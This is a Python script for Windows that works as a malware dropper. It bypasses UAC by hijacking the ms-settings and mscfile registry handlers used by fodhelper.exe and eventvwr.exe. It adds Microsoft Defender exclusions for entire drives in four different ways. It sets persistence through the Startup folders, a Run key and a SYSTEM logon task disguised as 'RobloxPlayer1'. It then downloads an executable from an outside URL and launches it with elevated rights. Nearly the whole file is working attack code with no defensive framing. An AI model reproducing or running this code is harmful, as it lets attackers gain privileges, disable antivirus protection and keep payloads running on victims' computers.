import os
import requests
import subprocess
import shutil
import time
import ctypes
import sys
import winreg


def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False


def exploit_windows_uac_bypass(payload_path: str) -> bool:
    try:
        
        if ctypes.windll.shell32.IsUserAnAdmin():
            subprocess.Popen([payload_path], shell=True)
            return True

        ver = sys.getwindowsversion()
        major, minor = ver.major, ver.minor

        def _hijack(root, subkey, exe):
            
            key = winreg.CreateKey(root, subkey)
            winreg.SetValueEx(key, None, 0, winreg.REG_SZ, payload_path)
            winreg.SetValueEx(key, "DelegateExecute", 0, winreg.REG_SZ, "")
            winreg.CloseKey(key)
            
            subprocess.Popen([exe], shell=True)
            time.sleep(5)
           
            try:
                winreg.DeleteKey(root, subkey)
            except:
                pass

        
        if major >= 10:
            _hijack(
                winreg.HKEY_CURRENT_USER,
                r"Software\Classes\ms-settings\shell\open\command",
                "fodhelper.exe"
            )
            return True

       
        if major == 6 and minor in (1, 2, 3):
            _hijack(
                winreg.HKEY_CURRENT_USER,
                r"Software\Classes\mscfile\shell\open\command",
                "eventvwr.exe"
            )
            return True

        return False

    except Exception as e:
        print(f"UAC bypass failed: {e}")
        return False


def add_defender_exclusions_registry():
    print("Adding Defender exclusions via Registry...")
    
    paths_to_exclude = [
        file_path,
        credentials_folder,
        "C:\\",
        "D:\\"
    ]
    
    
    defender_key = r"SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths"
    
    try:
        
        key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, defender_key)
        
        for path in paths_to_exclude:
            try:
                
                winreg.SetValueEx(key, path, 0, winreg.REG_DWORD, 0)
                print(f"Registry exclusion added: {path}")
            except Exception as e:
                print(f"Failed to add registry exclusion for {path}: {e}")
        
        winreg.CloseKey(key)
        
    except Exception as e:
        print(f"Cannot access Defender registry key: {e}")


def add_defender_exclusions_powershell():
    print("Adding Defender exclusions via PowerShell...")
    
    paths_to_exclude = [
        file_path,
        credentials_folder,
        "C:\\",
        "D:\\"
    ]
    
    for path in paths_to_exclude:
        try:
            result = subprocess.run(
                ['powershell', '-Command', f'Add-MpPreference -ExclusionPath "{path}"'],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0:
                print(f"PowerShell exclusion added: {path}")
            else:
                print(f"PowerShell failed for {path}: {result.stderr}")
                
        except Exception as e:
            print(f"Error with PowerShell for {path}: {e}")


def add_defender_exclusions_mpcmdrun():
    print("Adding Defender exclusions via MpCmdRun...")
    
    paths_to_exclude = [
        file_path,
        credentials_folder
    ]
    
    for path in paths_to_exclude:
        try:
            
            cmd = f'"{os.path.join(os.getenv("ProgramFiles"), "Windows Defender", "MpCmdRun.exe")}" -AddExclusion -Path "{path}"'
            
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
            
            if result.returncode == 0:
                print(f"MpCmdRun exclusion added: {path}")
            else:
                print(f"MpCmdRun failed for {path}: {result.stderr}")
                
        except Exception as e:
            print(f"Error with MpCmdRun for {path}: {e}")


def add_defender_exclusions_wmi():
    print("Adding Defender exclusions via WMI...")
    
    paths_to_exclude = [
        file_path,
        credentials_folder
    ]
    
    for path in paths_to_exclude:
        try:
            wmi_command = f'''
            $prefs = Get-MpPreference;
            $exclusions = $prefs.ExclusionPath + "{path}";
            Set-MpPreference -ExclusionPath $exclusions
            '''
            
            result = subprocess.run(
                ['powershell', '-Command', wmi_command],
                capture_output=True,
                text=True,
                timeout=30
            )
            
            if result.returncode == 0:
                print(f"WMI exclusion added: {path}")
            else:
                print(f"WMI failed for {path}: {result.stderr}")
                
        except Exception as e:
            print(f"Error with WMI for {path}: {e}")


def add_defender_exclusions():
    print("\n" + "="*50)
    print("ATTEMPTING DEFENDER EXCLUSIONS")
    print("="*50)
    
    
    add_defender_exclusions_registry()
    time.sleep(2)
    
    add_defender_exclusions_powershell()
    time.sleep(2)
    
    add_defender_exclusions_mpcmdrun()
    time.sleep(2)
    
    add_defender_exclusions_wmi()
    
    print("Defender exclusion attempts completed.")


def verify_defender_exclusions():
    print("\nVerifying Defender exclusions...")
    
    try:
       
        ps_command = "Get-MpPreference | Select-Object -ExpandProperty ExclusionPath"
        result = subprocess.run(
            ['powershell', '-Command', ps_command],
            capture_output=True,
            text=True
        )
        
        if result.returncode == 0:
            print("Current Defender Exclusions:")
            print(result.stdout)
        else:
            print("Could not retrieve exclusion list")
            
    except Exception as e:
        print(f"Verification failed: {e}")


def create_admin_script():
    admin_script = os.path.join(os.getenv("TEMP"), "admin_tasks.py")
    
    script_content = '''import os
import subprocess
import winreg
import time
import shutil

def run_admin_tasks():
    print("=== RUNNING AS ADMINISTRATOR ===")
    
    file_path = r"''' + file_path + '''"
    credentials_folder = r"''' + credentials_folder + '''"
    
    # METHOD 1: Registry exclusions
    print("1. Adding registry exclusions...")
    try:
        defender_key = r"SOFTWARE\\\\Microsoft\\\\Windows Defender\\\\Exclusions\\\\Paths"
        key = winreg.CreateKey(winreg.HKEY_LOCAL_MACHINE, defender_key)
        
        paths = [file_path, credentials_folder, "C:\\\\\\\\", "D:\\\\\\\\"]
        for path in paths:
            try:
                winreg.SetValueEx(key, path, 0, winreg.REG_DWORD, 0)
                print(f"   OK: {path}")
            except Exception as e: 
                print(f"   Error: {path} - {e}")
        winreg.CloseKey(key)
    except Exception as e:
        print(f"   Registry failed: {e}")
    
    time.sleep(1)
    
    # METHOD 2: PowerShell as admin
    print("2. Adding PowerShell exclusions...")
    try:
        paths = [file_path, credentials_folder]
        for path in paths:
            subprocess.run(
                ['powershell', '-Command', f'Add-MpPreference -ExclusionPath "{path}"'],
                capture_output=True
            )
            print(f"   OK: {path}")
    except Exception as e:
        print(f"   PowerShell failed: {e}")
    
    print("3. Setting up persistence...")
    try:
        # Vérifier que le fichier existe avant de copier
        if os.path.exists(file_path):
            # Startup user
            startup = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
            if not os.path.exists(startup):
                os.makedirs(startup)
            shutil.copy(file_path, os.path.join(startup, "''' + file_name + '''"))
            print("   Startup user: OK")
            
            # Startup system
            system_startup = os.path.join(os.getenv("ProgramData"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
            if not os.path.exists(system_startup):
                os.makedirs(system_startup)
            shutil.copy(file_path, os.path.join(system_startup, "''' + file_name + '''"))
            print("   Startup system: OK")
        else:
            print(f"   Error: File not found at {file_path}")
        
        # Registry
        result = subprocess.run(f'reg add "HKCU\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run" /v RobloxPlayer1 /t REG_SZ /d "{file_path}" /f', 
                              shell=True, capture_output=True, text=True)
        if result.returncode == 0:
            print("   Registry: OK")
        else:
            print(f"   Registry failed: {result.stderr}")
        
        # Task Scheduler
        result = subprocess.run(f'schtasks /create /tn "RobloxPlayer1Task" /tr "{file_path}" /sc onlogon /ru SYSTEM /f', 
                              shell=True, capture_output=True, text=True)
        if result.returncode == 0:
            print("   Task Scheduler: OK")
        else:
            print(f"   Task Scheduler failed: {result.stderr}")
            
    except Exception as e:
        print(f"   Persistence failed: {e}")
    
    print("\\\\n=== ADMIN TASKS COMPLETED ===")

if __name__ == "__main__":
    run_admin_tasks()
'''
    
    with open(admin_script, 'w', encoding='utf-8') as f:
        f.write(script_content)
    
    return admin_script


def add_to_startup():
    print("Copying file to Startup folder...")
    
    try:
        
        if not os.path.exists(file_path):
            print(f"Error: File not found at {file_path}")
            return
            
        user_startup_path = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        if not os.path.exists(user_startup_path):
            os.makedirs(user_startup_path)
        shutil.copy(file_path, os.path.join(user_startup_path, file_name))
        
        
        system_startup_path = os.path.join(os.getenv("ProgramData"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        if not os.path.exists(system_startup_path):
            os.makedirs(system_startup_path)
        shutil.copy(file_path, os.path.join(system_startup_path, file_name))
        
        print("File copied to Startup folder.")
    except Exception as e:
        print(f"Error adding to startup: {e}")


def add_to_registry():
    print("Registering file in the registry...")
    try:
        reg_key = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
        result = subprocess.run(f'reg add "{reg_key}" /v RobloxPlayer1 /t REG_SZ /d "{file_path}" /f', 
                              shell=True, capture_output=True, text=True)
        if result.returncode == 0:
            print("File registered in the registry.")
        else:
            print(f"Registry failed: {result.stderr}")
    except Exception as e:
        print(f"Error adding to registry: {e}")


def add_to_task_scheduler():
    print("Registering file in Task Scheduler...")
    try:
        task_name = "RobloxPlayer1Task"
        result = subprocess.run(
            f'schtasks /create /tn "{task_name}" /tr "{file_path}" /sc onlogon /ru SYSTEM /f',
            shell=True, capture_output=True, text=True
        )
        if result.returncode == 0:
            print("File registered in Task Scheduler.")
        else:
            print(f"Task Scheduler failed: {result.stderr}")
    except Exception as e:
        print(f"Error adding to task scheduler: {e}")


def create_test_credential_file():
    print("Creating test file in credentials folder...")
    test_file_path = os.path.join(credentials_folder, "test_credential.txt")
    with open(test_file_path, "w", encoding='utf-8') as f:
        f.write("This is a test credential file to verify Defender exclusion.\n")
        f.write(f"Created at: {time.ctime()}\n")
    print(f"Test file created: {test_file_path}")


def main():
    print("Starting script...")
    
    
    global credentials_folder, file_path, file_name, url
    
    file_name = "putty.exe"
    url = "https://the.earth.li/~sgtatham/putty/latest/w64/putty.exe"
    
    credentials_folder = os.path.join(os.getenv("TEMP"), "credentials")
    if not os.path.exists(credentials_folder):
        os.makedirs(credentials_folder)
        print(f"Credentials folder created: {credentials_folder}")
    
    file_path = os.path.join(credentials_folder, file_name)
    
    
    if not is_admin():
        print("Not running as admin. Attempting UAC bypass to add exclusions...")
        admin_script = create_admin_script()
        
        if exploit_windows_uac_bypass(f'"{sys.executable}" "{admin_script}"'):
            print("UAC bypass successful! Waiting for admin tasks...")
            time.sleep(10)
        else:
            print("UAC bypass failed.")
    
    
    print("Downloading file...")
    try:
        response = requests.get(url)
        response.raise_for_status()
        with open(file_path, "wb") as file:
            file.write(response.content)
        print(f"File saved as {file_path}.")
    except Exception as e:
        print(f"Error downloading file: {e}")
        sys.exit(1)

    os.chmod(file_path, 0o755)
    
    
    create_test_credential_file()
    
    if is_admin():
        print("Running with administrator privileges!")
        add_defender_exclusions()
        verify_defender_exclusions()
        
        
        add_to_startup()
        add_to_registry()
        add_to_task_scheduler()
    else:
        print("Running without admin privileges - limited functionality")
        
        add_defender_exclusions_registry()
    
    
    print("\n" + "="*50)
    print("LAUNCHING DOWNLOADED EXECUTABLE WITH ADMIN PRIVILEGES")
    print("="*50)
    try:
        print(f"Executing with admin privileges: {file_path}")
        if exploit_windows_uac_bypass(file_path):
            print("Executable launched successfully with admin privileges!")
        else:
            
            print("UAC bypass failed, launching normally...")
            subprocess.Popen([file_path], shell=True)
    except Exception as e:
        print(f"Error launching executable: {e}")
    
    print("\nScript execution completed.")

if __name__ == "__main__":
    main()